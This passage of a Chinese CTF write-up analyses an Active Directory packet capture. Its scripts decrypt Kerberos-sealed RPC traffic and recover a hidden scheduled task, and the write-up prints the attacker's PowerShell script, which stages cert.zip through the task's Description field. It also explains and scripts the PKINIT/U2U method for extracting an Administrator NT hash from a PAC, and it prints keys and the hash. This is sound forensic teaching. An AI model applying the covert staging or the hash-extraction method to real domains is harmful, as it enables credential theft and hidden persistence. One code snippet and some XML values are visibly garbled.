        if overlap >= len(segment.payload):
            continue

        new_start = start + overlap
        assembled.extend(segment.payload[overlap:])
        frame_marks.append((new_start, segment.frame))

    return bytes(assembled), frame_marks

def get_frame_for_offset(offset: int, frame_marks: list[tuple[int, int]]) -> int:
    starts = [start for start, _ in frame_marks]
    index = bisect_right(starts, offset) - 1
    if index < 0:
        raise ValueError(f"failed to resolve frame for stream offset {offset}")
    return frame_marks[index][1]

def extract_register_fragments_from_stream(
    stream_bytes: bytes,
    frame_marks: list[tuple[int, int]],
    call_id: int,
    opnum: int,
) -> list[Fragment]:
    fragments = []
    offset = 0
    while offset + 24 <= len(stream_bytes):
        if stream_bytes[offset] != 5:
            raise ValueError(f"unexpected DCE/RPC version byte at stream offset {offset}")

        frag_len = int.from_bytes(stream_bytes[offset + 8 : offset + 10], "little")
        if frag_len <= 0 or offset + frag_len > len(stream_bytes):
            raise ValueError(f"truncated DCE/RPC PDU at stream offset {offset}")

        pdu = stream_bytes[offset : offset + frag_len]
        offset += frag_len

        pkt_type = pdu[2]
        if pkt_type != 0:
            continue

        pdu_call_id = int.from_bytes(pdu[12:16], "little")
        pdu_opnum = int.from_bytes(pdu[22:24], "little")
        if pdu_call_id != call_id or pdu_opnum != opnum:
            continue

        auth_len = int.from_bytes(pdu[10:12], "little")
        stub_len = frag_len - 24 - 8 - auth_len
        if stub_len < 0:
            raise ValueError(f"invalid stub length at stream offset {offset - frag_len}")

        stub_start = 24
        stub_end = stub_start + stub_len
        sec_start = stub_end
        sec_end = sec_start + 8
        sec_trailer = pdu[sec_start:sec_end]
        auth_blob = pdu[sec_end : sec_end + auth_len]

        fragments.append(
            Fragment(
                frame=get_frame_for_offset(offset - frag_len, frame_marks),
                first_frag=bool(pdu[3] & 0x01),
                last_frag=bool(pdu[3] & 0x02),
                encrypted_stub_data=pdu[stub_start:stub_end],
                krb5_blob=auth_blob,
                auth_pad_len=sec_trailer[2],
                auth_type=sec_trailer[0],
                auth_level=sec_trailer[1],
                auth_ctx_id=int.from_bytes(sec_trailer[4:8], "little"),
            )
        )

    return fragments

def unwrap_initiator_fragment(fragment: Fragment, subkey: crypto.Key) -> bytes:
    token = GSSAPI_AES256.WRAP(fragment.krb5_blob[:16])
    rotated = fragment.krb5_blob[16:] + fragment.encrypted_stub_data
    rotate_by = (token["RRC"] + token["EC"]) % len(rotated)
    cipher_text = rotated[rotate_by:] + rotated[:rotate_by]

    # Kerberos RPC requests on this stream are wrapped with INITIATOR_SEAL (usage 24).
    plain_text = crypto._AES256CTS.decrypt(subkey, 24, cipher_text)
    data = plain_text[: -(token["EC"] + len(token))]
    if fragment.auth_pad_len:
        data = data[:-fragment.auth_pad_len]
    return data

def reassemble_register_request(fragments: list[Fragment], subkey: crypto.Key) -> bytes:
    if not fragments:
        raise ValueError("cannot reassemble an empty fragment list")
    if not fragments[0].first_frag:
        raise ValueError(f"first fragment is missing the FIRST_FRAG flag (frame {fragments[0].frame})")
    if not fragments[-1].last_frag:
        raise ValueError(f"last fragment is missing the LAST_FRAG flag (frame {fragments[-1].frame})")
    return b"".join(unwrap_initiator_fragment(fragment, subkey) for fragment in fragments)

def extract_task_xml(register_request: bytes) -> str:
    start = register_request.find(TASK_XML_MARKER)
    if start == -1:
        raise ValueError("UTF-16 task XML marker not found in decrypted register request")

    end = register_request.find(TASK_XML_END_MARKER, start)
    if end == -1:
        raise ValueError("task XML end marker not found in decrypted register request")

    xml_blob = register_request[start : end + len(TASK_XML_END_MARKER)]

    if len(xml_blob) % 2:
        xml_blob = xml_blob[:-1]

    return xml_blob.decode("utf-16le")

def parse_helper_key_from_script(arguments: str) -> tuple[str, str]:
    encoded_match = re.search(r"-enc\s+([A-Za-z0-9+/=]+)", arguments)
    if not encoded_match:
        raise ValueError("failed to locate PowerShell -enc payload in task arguments")

    ps_script = base64.b64decode(encoded_match.group(1)).decode("utf-16le")
    key_match = re.search(r'FromBase64String\("([^"]+)"\)', ps_script)
    if not key_match:
        raise ValueError("failed to locate embedded AES helper key in PowerShell script")

    return key_match.group(1), ps_script

def decrypt_description_to_zip(description_b64: str, helper_key_b64: str) -> bytes:
    helper_key = base64.b64decode(helper_key_b64)
    blob = base64.b64decode(description_b64)
    iv, ciphertext = blob[:16], blob[16:]

    plaintext = AES.new(helper_key, AES.MODE_CBC, iv).decrypt(ciphertext)
    decoded_b64 = unpad(plaintext, AES.block_size).decode("utf-8")
    return base64.b64decode(decoded_b64)

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--pcap", default="suctf-ad.pcapng")
    parser.add_argument("--tshark", default=DEFAULT_TSHARK)
    parser.add_argument("--keytab", default="kanna.keytab")
    parser.add_argument("--stream", type=int, default=5)
    parser.add_argument("--register-call-id", type=int, default=2)
    parser.add_argument("--register-opnum", type=int, default=1)
    parser.add_argument("--ap-rep-frame", type=int, default=876)
    parser.add_argument("--xml-out", default="JlWveTli_register_task.xml")
    parser.add_argument("--zip-out", default="cert.zip")
    args = parser.parse_args()

    pcap = Path(args.pcap)
    keytab = Path(args.keytab)

    subkey = get_ap_rep_subkey(args.tshark, pcap, keytab, args.ap_rep_frame)
    fragments = get_register_fragments(
        args.tshark,
        pcap,
        args.stream,
        args.register_call_id,
        args.register_opnum,
    )

    register_request = reassemble_register_request(fragments, subkey)
    task_xml = extract_task_xml(register_request)

    root = ET.fromstring(task_xml)
    description = root.findtext(".//ts:Description", namespaces=TASK_XML_NS)
    arguments = root.findtext(".//ts:Arguments", namespaces=TASK_XML_NS)
    task_uri = root.findtext(".//ts:URI", namespaces=TASK_XML_NS)
    if not description or not arguments:
        raise ValueError("failed to parse Description/Arguments from recovered task XML")

    helper_key_b64, ps_script = parse_helper_key_from_script(arguments)
    zip_bytes = decrypt_description_to_zip(description, helper_key_b64)

    xml_out = Path(args.xml_out)
    zip_out = Path(args.zip_out)
    xml_out.write_text(task_xml, encoding="utf-8")
    zip_out.write_bytes(zip_bytes)

    print("ap_rep_subkey", subkey.contents.hex())
    print("fragment_count", len(fragments))
    print("helper_key_b64", helper_key_b64)
    print("task_uri", task_uri or "")
    print("xml_out", str(xml_out))
    print("zip_out", str(zip_out))
    print("zip_len", len(zip_bytes))
    print("zip_sha256", hashlib.sha256(zip_bytes).hexdigest())
    print("powershell_head", ps_script.splitlines()[0] if ps_script else "")

if __name__ == "__main__":
    main()
```

```xml
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.3" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>VDcNfSgVXze62  </RegistrationInfo>
  <Triggers>
    <CalendarTrigger>
      <StartBoundary>2015-07-15T20:35:13.2757294</StartBoundary>
      <Enabled>true</Enabled>
      <ScheduleByDay>
        <DaysInterval>1</DaysInterval>
      </ScheduleByDay>
    </CalendarTrigger>
  </Triggers>
  <Principals>
    <Principal id="LocalSystem">
      <UserId>S-1-5-18</UserId>
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT1M</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="LocalSystem">
    <Exec>
      <Command>powershell.exe</Command>
      <Arguments>-NonInteractive -enc JAB0AGEAcgBn    </Exec>
  </Actions>
</Task>
```

![image.png](./images/04.webp)

```powershell
$target_path = "C:\cert.zip"
$taskPath = "\"
$encryptionKey = [System.Convert]::FromBase64String("PYake61OOYCKw0zg+oT/Qg==")
function ConvertTo-Base64($byteArray) {
    [System.Convert]::ToBase64String($byteArray)
}

function ConvertFrom-Base64($base64String) {
    [System.Convert]::FromBase64String($base64String)
}

function Encrypt-Data($key, $data) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $aesManaged.Key = $key
    $aesManaged.GenerateIV()
    $encryptor = $aesManaged.CreateEncryptor()
    $utf8Bytes = [System.Text.Encoding]::UTF8.GetBytes($data)
    $encryptedData = $encryptor.TransformFinalBlock($utf8Bytes, 0, $utf8Bytes.Length)
    $combinedData = $aesManaged.IV + $encryptedData
    return ConvertTo-Base64 $combinedData
}

function Decrypt-Data($key, $encryptedData) {
    $aesManaged = New-Object System.Security.Cryptography.AesManaged
    $aesManaged.Mode = [System.Security.Cryptography.CipherMode]::CBC
    $aesManaged.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
    $combinedData = ConvertFrom-Base64 $encryptedData
    $aesManaged.IV = $combinedData[0..15]
    $aesManaged.Key = $key
    $decryptor = $aesManaged.CreateDecryptor()
    $encryptedDataBytes = $combinedData[16..$combinedData.Length]
    $decryptedDataBytes = $decryptor.TransformFinalBlock($encryptedDataBytes, 0, $encryptedDataBytes.Length)
    return [System.Text.Encoding]::UTF8.GetString($decryptedDataBytes)
}
$scheduler = New-Object -ComObject Schedule.Service
$scheduler.Connect()
try {
    $result = ""
    $folder = $scheduler.GetFolder($taskPath)
    $task = $folder.GetTask("JlWveTli")
    $definition = $task.Definition
    if (Test-Path -Path $target_path) {
        $result = "[-] File already exists."
    }else{
        try {
            $description = $definition.RegistrationInfo.Description
            $decryptedDescription = Decrypt-Data $encryptionKey $description
            # base64 decode get raw data and save it to file
            $decodeData = ConvertFrom-Base64 $decryptedDescription
            # if target path not exists, create it
            $dir = Split-Path $target_path
            if (!(Test-Path -Path $dir)) {
                New-Item -ItemType Directory -Path $dir
            }
            $decodeData | Set-Content -Path "C:\cert.zip" -Encoding Byte
            $result = "[+] Success."
        }
        catch {
            $result = $_.Exception.Message
        }
    }
    $encryptedResult = Encrypt-Data $encryptionKey $result

    $definition.RegistrationInfo.Description = $encryptedResult
    $user = $task.Principal.UserId
    $folder.RegisterTaskDefinition($task.Name, $definition, 6, $user, $null, $task.Definition.Principal.LogonType)
}catch {
    Write-Error "Failed.."
}
finally {
    [System.Runtime.InteropServices.Marshal]::ReleaseComObject($scheduler) | Out-Null
}
[Environment]::Exit(0)
```

其中 cert.jpg 和 hint.txt 未加密,cert.jpg 通过 steghide 解密得到 poem.txt

![image.png](./images/05.webp)

```
濑水晚霞映海天,户外潮声入远烟。
环佩清姿临碧浪,奈何人间少此颜。
倾心落日添柔影,城畔微风动鬓边。
绝代芳华如画里,色映云霞胜月妍。
```

通过 hint.txt 的内容的提示

```
潮声只听开口处
The sea listens where the lines begin
```

然后也可以顶针看出是藏头诗所以密码为 `濑户环奈倾城绝色`,然后解压后测试可知 `administrator.pfx` 密码为空, `key` 实际是后续 `PKINIT AS-REP key`, `wiredc.ccache` 里存的是 `[email protected]` 的 TGT

然后到第三步

```powershell
tshark.exe -r .\suctf-ad.pcapng -Y "frame.number==779 || frame.number==783" -V | Select-String -Pattern "msg-type|padata-type|PA-PK-AS-REQ|PKINIT|cname-string|sname-string"

    [Protocols in frame: eth:ethertype:ip:tcp:kerberos:cms:pkinit:pkixalgs:x509sat:x509sat:x509sat:x509sat:x509ce:x509ce:x509sat:x509ce:x509ce:x509ce:pkix1
implicit:x509ce:x509ce:x509ce:x509ce:x509sat:x509sat:x509sat:cms:cms]
        msg-type: krb-as-req (10)
                padata-type: pA-PAC-REQUEST (128)
            PA-DATA pA-PK-AS-REQ
                padata-type: pA-PK-AS-REQ (16)
                cname-string: 1 item
                sname-string: 2 items
    [Protocols in frame: eth:ethertype:ip:tcp:kerberos:cms:pkinit:x509sat:x509sat:x509sat:x509sat:x509sat:x509ce:x509ce:cms:cms:cms:x509ce:x509ce:x509ce:pk
ix1implicit:x509ce:x509ce:x509sat:x509sat:x509sat:cms:cms]
        msg-type: krb-as-rep (11)
                padata-type: pA-PK-AS-REP (17)
            cname-string: 1 item
                sname-string: 2 items
```

能看得出就是用 pfx 做 PKINIT

```powershell
tshark -r .\suctf-ad.pcapng -Y "frame.number==793 || frame.number==795" -V | Select-String -Pattern "msg-type|enc-tkt-in-skey|additional-tickets|sname-string|etype"

msg-type: krb-tgs-req (12)
                    msg-type: krb-ap-req (14)
                            sname-string: 2 items
                            etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
                        etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
        .... 1... = enc-tkt-in-skey: True
        sname-string: 1 item
    etype: 2 items
        ENCTYPE: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
        ENCTYPE: eTYPE-ARCFOUR-HMAC-MD5 (23)
    additional-tickets: 1 item
                sname-string: 2 items
                etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
msg-type: krb-tgs-rep (13)
        sname-string: 1 item
        etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
    etype: eTYPE-AES256-CTS-HMAC-SHA1-96 (18)
```

抓包里能看到 793 和 795 两个帧,793 是一个 TGS-REQ,里面带了 `enc-tkt-in-skey: True`,这就是典型的 [getnthash.py](https://github.com/dirkjanm/PKINITtools/blob/master/getnthash.py) 的行为——通过 U2U(User-to-User)请求,把 NT Hash 藏在返回票据的 PAC 里带出来。

所以整个解密链路大概是这样的：

**第一步：拿 TGT Session Key**

`wiredc.ccache` 里存着一张 TGT,用 impacket 的 `CCache` 直接读就行：

```python
from impacket.krb5.ccache import CCache cc = CCache.loadFile("wiredc.ccache") print(cc.credentials[0]["key"]["keyvalue"].hex()) *# e7d900a23fd982ccf1f4142a360291735e4af423e0e7255a53e6102afd27f352*
```

这个 key 后面要用两次。

**第二步：用 tshark 把 795 帧的 TCP payload 导出来**

```bash
tshark -r suctf-ad.pcapng -Y "frame.number==795" -T fields -e tcp.payload
```

拿到的 hex 前 4 字节是 Kerberos Record Mark,砍掉之后就是标准的 DER 编码 TGS-REP。

**第三步：解 TGS-REP 外层 enc-part**

这一层用 TGT Session Key + key usage 8 来解。解开之后得到 `EncTGSRepPart`,里面能看到这次 U2U 请求返回的 reply session key:

```
8a7b4f14f7ef683fd064d629a8c76c9a981c7767e5050598e35e06b021cbb52a
```

这一步主要是验证解密链路没问题,reply session key 本身后面用不到

**第四步：解 Ticket 里的 enc-part,拿 PAC**

因为 793 的请求里带了 `enc-tkt-in-skey` 和 `additional-tickets` (就是那张 krbtgt 的 TGT),所以 795 返回的服务票据不是用服务长期密钥加密的,而是用 **TGT Session Key** 加密的,key usage = 2。

解开 `EncTicketPart` 之后,沿着 `authorization-data → AD-IF-RELEVANT → AD-WIN2K-PAC` 一路找下去,就能拿到完整的 PAC(1072 bytes)

**第五步：从 PAC 里找 PAC_CREDENTIAL_INFO 并解密**

PAC 里有好几个 `PAC_INFO_BUFFER`,我们要的是 `ulType = 2` 的那个,也就是 `PAC_CREDENTIAL_INFO`。参考 [impacket/describeTicket.py](https://github.com/fortra/impacket/blob/master/examples/describeTicket.py) 里的处理方式,这个结构里 `EncryptionType = 18`,说明 `SerializedData` 还有一层加密。

**注意这里不能再用 TGT Session Key 了**,要换成 PKINIT 那一步产生的 AS-REP Key,也就是 `cert.zip` 里那个 `key` 文件存的 32 字节：

```
01ea8c39173e5e4afbb5a6580b118e4cc21b16d399b8e2322b9090e68acd080a
```

用这个 key + key usage 16 解密,得到 112 字节的序列化数据。

**第六步：拆序列化数据,拿 NT Hash**

解出来的 112 字节,开头是一个 `TypeSerialization1` 的 NDR 头,跳过之后是 `PAC_CREDENTIAL_DATA`,里面包了一个 `NTLM` 类型的 `SECPKG_SUPPLEMENTAL_CRED`,按 `NTLM_SUPPLEMENTAL_CREDENTIAL` 结构解析就能直接读到 NT Hash:

```
NtPassword = bedcf78571904538b1919672e4521c4e
```

Administrator 的 NT Hash 就是 `bedcf78571904538b1919672e4521c4e`,完整脚本如下

```python
import argparse
import subprocess
from pathlib import Path

from pyasn1.codec.der import decoder

from impacket.dcerpc.v5.rpcrt import TypeSerialization1
from impacket.krb5 import crypto
from impacket.krb5.asn1 import AD_IF_RELEVANT, EncTGSRepPart, EncTicketPart, TGS_REP
from impacket.krb5.ccache import CCache
from impacket.krb5.constants import AuthorizationDataType
from impacket.krb5.pac import (
    NTLM_SUPPLEMENTAL_CREDENTIAL,
    PAC_CREDENTIAL_DATA,
    PAC_CREDENTIAL_INFO,
    PAC_INFO_BUFFER,
    PACTYPE,
)

DEFAULT_TSHARK = r"C:\Program Files\Wireshark\tshark.exe"

def get_frame_tcp_payload(tshark: str, pcap: Path, frame: int) -> bytes:
    result = subprocess.run(
        [
            tshark,
            "-r",
            str(pcap),
            "-Y",
            f"frame.number=={frame}",
            "-T",
            "fields",
            "-e",
            "tcp.payload",
        ],
        check=True,
        capture_output=True,
        text=True,
        encoding="utf-8",
    )
    return bytes.fromhex(result.stdout.strip())

def get_tgt_session_key(ccache_path: Path) -> bytes:
    ccache = CCache.loadFile(str(ccache_path))
    if not ccache.credentials:
        raise ValueError("no credentials found in ccache")
    return bytes(ccache.credentials[0]["key"]["keyvalue"])

def decrypt_tgs_rep_enc_part(rep, tgt_session_key: bytes) -> tuple[int, object]:
    key = crypto.Key(18, tgt_session_key)
    cipher_text = bytes(rep["enc-part"]["cipher"])
    for usage in (8, 9):
        try:
            plain = crypto._enctype_table[18].decrypt(key, usage, cipher_text)
            return usage, decoder.decode(plain, asn1Spec=EncTGSRepPart())[0]
        except Exception:
            continue
    raise ValueError("failed to decrypt TGS-REP enc-part with usage 8/9")

def decrypt_ticket_pac(rep, tgt_session_key: bytes) -> bytes:
    key = crypto.Key(18, tgt_session_key)
    plain_ticket = crypto._enctype_table[18].decrypt(
        key,
        2,
        bytes(rep["ticket"]["enc-part"]["cipher"]),
    )
    enc_ticket = decoder.decode(plain_ticket, asn1Spec=EncTicketPart())[0]

    ad_if_relevant = None
    for ad in enc_ticket["authorization-data"]:
        if int(ad["ad-type"]) == AuthorizationDataType.AD_IF_RELEVANT.value:
            ad_if_relevant = decoder.decode(bytes(ad["ad-data"]), asn1Spec=AD_IF_RELEVANT())[0]
            break
    if ad_if_relevant is None:
        raise ValueError("AD-IF-RELEVANT not found in decrypted ticket")

    for ad in ad_if_relevant:
        if int(ad["ad-type"]) == 128:
            return bytes(ad["ad-data"])

    raise ValueError("PAC not found in decrypted ticket")

def extract_pac_credential_info_blob(pac_bytes: bytes) -> bytes:
    pac = PACTYPE(pac_bytes)
    for index in range(pac["cBuffers"]):
        info = PAC_INFO_BUFFER(pac["Buffers"][index * 16 : (index + 1) * 16])
        if info["ulType"] == 2:
            start = info["Offset"]
            end = start + info["cbBufferSize"]
            return pac_bytes[start:end]
    raise ValueError("PAC_CREDENTIAL_INFO not found")

def decrypt_pac_credentials(cred_info_blob: bytes, asrep_key: bytes) -> bytes:
    cred_info = PAC_CREDENTIAL_INFO(cred_info_blob)
    enc_type = int(cred_info["EncryptionType"])
    key = crypto.Key(enc_type, asrep_key)
    return crypto._enctype_table[enc_type].decrypt(key, 16, cred_info["SerializedData"])

def extract_nt_hash(serialized_credentials: bytes) -> tuple[str, int, int]:
    type_header = TypeSerialization1(serialized_credentials)
    # A 4-byte referent follows the NDR type serialization header.
    credential_data = PAC_CREDENTIAL_DATA(serialized_credentials[len(type_header) + 4 :])

    for cred in credential_data["Credentials"]:
        package_name = str(cred["PackageName"])
        cred_bytes = b"".join(cred["Credentials"])
        if package_name.upper() != "NTLM":
            continue
        ntlm = NTLM_SUPPLEMENTAL_CREDENTIAL(cred_bytes)
        return ntlm["NtPassword"].hex(), int(ntlm["Version"]), int(ntlm["Flags"])

    raise ValueError("NTLM supplemental credential not found")

def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--pcap", default="suctf-ad.pcapng")
    parser.add_argument("--tshark", default=DEFAULT_TSHARK)
    parser.add_argument("--frame", type=int, default=795)
    parser.add_argument("--ccache", default="wiredc.ccache")
    parser.add_argument("--asrep-key-file", default="key")
    args = parser.parse_args()

    pcap = Path(args.pcap)
    payload = get_frame_tcp_payload(args.tshark, pcap, args.frame)
    rep = decoder.decode(payload[4:], asn1Spec=TGS_REP())[0]

    tgt_session_key = get_tgt_session_key(Path(args.ccache))
    outer_usage, enc_tgs_rep_part = decrypt_tgs_rep_enc_part(rep, tgt_session_key)
    pac_bytes = decrypt_ticket_pac(rep, tgt_session_key)
    cred_info_blob = extract_pac_credential_info_blob(pac_bytes)

    asrep_key = bytes.fromhex(Path(args.asrep_key_file).read_text().strip())
    serialized_credentials = decrypt_pac_credentials(cred_info_blob, asrep_key)
    nt_hash, ntlm_version, ntlm_flags = extract_nt_hash(serialized_credentials)

    print("frame", args.frame)
    print("outer_enc_part_usage", outer_usage)
    print("tgt_session_key", tgt_session_key.hex())
    print("u2u_reply_session_key", bytes(enc_tgs_rep_part["key"]["keyvalue"]).hex())
    print("asrep_key", asrep_key.hex())
    print("pac_len", len(pac_bytes))
    print("serialized_credentials_len", len(serialized_credentials))
    print("ntlm_version", ntlm_version)
    print("ntlm_flags", ntlm_flags)
    print("administrator_nt_hash", nt_hash)

if __name__ == "__main__":
    main()
```

得到

```powershell
frame 795
outer_enc_part_usage 8
tgt_session_key e7d900a23fd982ccf1f4142a360291735e4af423e0e7255a53e6102afd27f352
u2u_reply_session_key 8a7b4f14f7ef683fd064d629a8c76c9a981c7767e5050598e35e06b021cbb52a
asrep_key 01ea8c39173e5e4afbb5a6580b118e4cc21b16d399b8e2322b9090e68acd080a
pac_len 1072
serialized_credentials_len 112
ntlm_version 0
ntlm_flags 2
administrator_nt_hash bedcf78571904538b1919672e4521c4e
```

解密得到管理员密码

![image.png](./images/06.webp)

然后再写脚本提取这里的定时任务

```python
import argparse
import base64
import hashlib
import re
import subprocess
from bisect import bisect_right
from dataclasses import dataclass
from pathlib import Path
from typing import Iterable
from xml.etree import ElementTree as ET

from impacket.krb5 import crypto
from impacket.krb5.gssapi import GSSAPI_AES256

DEFAULT_TSHARK = r"C:\Program Files\Wireshark\tshark.exe"
TASK_XML_MARKER = "<?xml".encode("utf-16le")
TASK_XML_END_MARKER = "</Task>".encode("utf-16le")
TASK_XML_NS = {"ts": " http://schemas.microsoft.com/windows/2004/02/mit/task" }

@dataclass
class Fragment:
    frame: int
    first_frag: bool
    last_frag: bool
    encrypted_stub_data: bytes
    krb5_blob: bytes
    auth_pad_len: int
    auth_type: int
    auth_level: int
    auth_ctx_id: int

@dataclass
class TcpSegment:
    frame: int
    seq: int
    payload: bytes

def tshark_tsv(tshark: str, args: Iterable[str]) -> list[list[str]]:
    result = subprocess.run(
        [tshark, *args],
        check=True,
        capture_output=True,
        text=True,
        encoding="utf-8",
    )
    rows = []
    for line in result.stdout.splitlines():
        if not line.strip():
            continue
        rows.append(line.split("\t"))
    return rows

def normalize_hex(value: str) -> str:
    return value.replace(":", "").replace(",", "").strip()

def hex_to_bytes(value: str) -> bytes:
    cleaned = normalize_hex(value)
    return bytes.fromhex(cleaned) if cleaned else b""

def first_non_empty(values: list[str]) -> str:
    for value in values:
        cleaned = value.strip()
        if cleaned:
            return cleaned
    raise ValueError("expected a non-empty tshark field")

def get_ap_rep_subkey(tshark: str, pcap: Path, keytab: Path, frame: int) -> crypto.Key:
    rows = tshark_tsv(
        tshark,
        [
            "-r",
            str(pcap),
            "-o",
            "kerberos.decrypt:TRUE",
            "-o",
            f"kerberos.file:{keytab}",
            "-Y",
            f"frame.number=={frame}",
            "-T",
            "fields",
            "-e",
            "kerberos.keyvalue",
            "-e",
            "kerberos.keytype",
        ],
    )
    if not rows:
        raise ValueError(f"frame {frame} not found when extracting AP-REP subkey")

    keyvalue = normalize_hex(first_non_empty(rows[0]))
    if not keyvalue:
        raise ValueError("failed to recover encAPRepPart_subkey via tshark")

    keytype = 18
    for value in rows[0][1:]:
        value = value.strip()
        if value:
            keytype = int(value)
            break

    return crypto.Key(keytype, bytes.fromhex(keyvalue))

def get_stream_segments(tshark: str, pcap: Path, stream: int) -> dict[tuple[int, int], list[TcpSegment]]:
    rows = tshark_tsv(
        tshark,
        [
            "-r",
            str(pcap),
            "-Y",
            f"tcp.stream=={stream} && tcp.len>0",
            "-T",
            "fields",
            "-e",
            "frame.number",
            "-e",
            "tcp.srcport",
            "-e",
            "tcp.dstport",
            "-e",
            "tcp.seq_raw",
            "-e",
            "tcp.payload",
        ],
    )

    grouped_segments: dict[tuple[int, int], list[TcpSegment]] = {}
    for row in rows:
        row += [""] * (5 - len(row))
        frame = int(row[0])
        src_port = int(row[1])
        dst_port = int(row[2])
        seq = int(row[3])
        payload = hex_to_bytes(row[4])
        if not payload:
            continue
        grouped_segments.setdefault((src_port, dst_port), []).append(
            TcpSegment(frame=frame, seq=seq, payload=payload)
        )

    return grouped_segments

def reassemble_tcp_segments(segments: list[TcpSegment]) -> tuple[bytes, list[tuple[int, int]]]:
    if not segments:
        raise ValueError("cannot reassemble an empty TCP direction")

    segments = sorted(segments, key=lambda segment: (segment.seq, segment.frame))
    base_seq = segments[0].seq
    assembled = bytearray()
    frame_marks: list[tuple[int, int]] = []

    for segment in segments:
        start = segment.seq - base_seq
        overlap = len(assembled) - start
        if overlap < 0:
            raise ValueError(f"missing TCP bytes before frame {segment.frame}")
        if overlap >= len(segment.payload):
            continue

        new_start = start + overlap
        assembled.extend(segment.payload[overlap:])
        frame_marks.append((new_start, segment.frame))

    return bytes(assembled), frame_marks

def get_frame_for_offset(offset: int, frame_marks: list[tuple[int, int]]) -> int:
    starts = [start for start, _ in frame_marks]
    index = bisect_right(starts, offset) - 1
    if index < 0:
        raise ValueError(f"failed to resolve frame for stream offset {offset}")
    return frame_marks[index][1]

def extract_fragments_from_stream(
    stream_bytes: bytes,
    frame_marks: list[tuple[int, int]],
    pkt_type: int,
    call_id: int,
    opnum: int | None = None,
) -> list[Fragment]:
    fragments = []
    offset = 0
    while offset + 24 <= len(stream_bytes):
        if stream_bytes[offset] != 5:
            raise ValueError(f"unexpected DCE/RPC version byte at stream offset {offset}")

        frag_len = int.from_bytes(stream_bytes[offset + 8 : offset + 10], "little")
        if frag_len <= 0 or offset + frag_len > len(stream_bytes):
            raise ValueError(f"truncated DCE/RPC PDU at stream offset {offset}")

        pdu = stream_bytes[offset : offset + frag_len]
        offset += frag_len

        if pdu[2] != pkt_type:
            continue

        pdu_call_id = int.from_bytes(pdu[12:16], "little")
        if pdu_call_id != call_id:
            continue

        if pkt_type == 0 and opnum is not None:
            pdu_opnum = int.from_bytes(pdu[22:24], "little")
            if pdu_opnum != opnum:
                continue

        auth_len = int.from_bytes(pdu[10:12], "little")
        stub_len = frag_len - 24 - 8 - auth_len
        if stub_len < 0:
            raise ValueError(f"invalid stub length at stream offset {offset - frag_len}")

        stub_start = 24
        stub_end = stub_start + stub_len
        sec_start = stub_end
        sec_end = sec_start + 8
        sec_trailer = pdu[sec_start:sec_end]
        auth_blob = pdu[sec_end : sec_end + auth_len]

        fragments.append(
            Fragment(
                frame=get_frame_for_offset(offset - frag_len, frame_marks),
                first_frag=bool(pdu[3] & 0x01),
                last_frag=bool(pdu[3] & 0x02),
                encrypted_stub_data=pdu[stub_start:stub_end],
                krb5_blob=auth_blob,
                auth_pad_len=sec_trailer[2],
                auth_type=sec_trailer[0],
                auth_level=sec_trailer[1],
                auth_ctx_id=int.from_bytes(sec_trailer[4:8], "little"),
            )
        )

    return fragments

def get_fragments(
    tshark: str,
    pcap: Path,
    stream: int,
    src_port: int,
    pkt_type: int,
    call_id: int,
    opnum: int | None = None,
) -> list[Fragment]:
    stream_segments = get_stream_segments(tshark, pcap, stream)
    direction = None
    for endpoint_pair, segments in stream_segments.items():
        if endpoint_pair[0] == src_port:
            direction = (endpoint_pair, segments)
            break
    if direction is None:
        directions = ", ".join(f"{src}->{dst}" for src, dst in stream_segments)
        raise ValueError(f"source port {src_port} not found in stream {stream}; got {directions}")

    _, segments = direction
    stream_bytes, frame_marks = reassemble_tcp_segments(segments)
    fragments = extract_fragments_from_stream(stream_bytes, frame_marks, pkt_type, call_id, opnum)
    if not fragments:
        raise ValueError(f"no fragments found for pkt_type={pkt_type}, call_id={call_id}, opnum={opnum}")
    return fragments

def unwrap_fragment(fragment: Fragment, subkey: crypto.Key, usage: int) -> bytes:
    token = GSSAPI_AES256.WRAP(fragment.krb5_blob[:16])
    rotated = fragment.krb5_blob[16:] + fragment.encrypted_stub_data
    rotate_by = (token["RRC"] + token["EC"]) % len(rotated)
    cipher_text = rotated[rotate_by:] + rotated[:rotate_by]

    plain_text = crypto._AES256CTS.decrypt(subkey, usage, cipher_text)
    data = plain_text[: -(token["EC"] + len(token))]
    if fragment.auth_pad_len:
        data = data[:-fragment.auth_pad_len]
    return data

def reassemble_stub(fragments: list[Fragment], subkey: crypto.Key, usage: int) -> bytes:
    if not fragments:
        raise ValueError("cannot reassemble an empty fragment list")
    if not fragments[0].first_frag:
        raise ValueError(f"first fragment is missing the FIRST_FRAG flag (frame {fragments[0].frame})")
    if not fragments[-1].last_frag:
        raise ValueError(f"last fragment is missing the LAST_FRAG flag (frame {fragments[-1].frame})")
    return b"".join(unwrap_fragment(fragment, subkey, usage) for fragment in fragments)

def extract_task_xml(stub_data: bytes) -> str:
    start = stub_data.find(TASK_XML_MARKER)
    if start == -1:
        raise ValueError("UTF-16 task XML marker not found in decrypted stub")

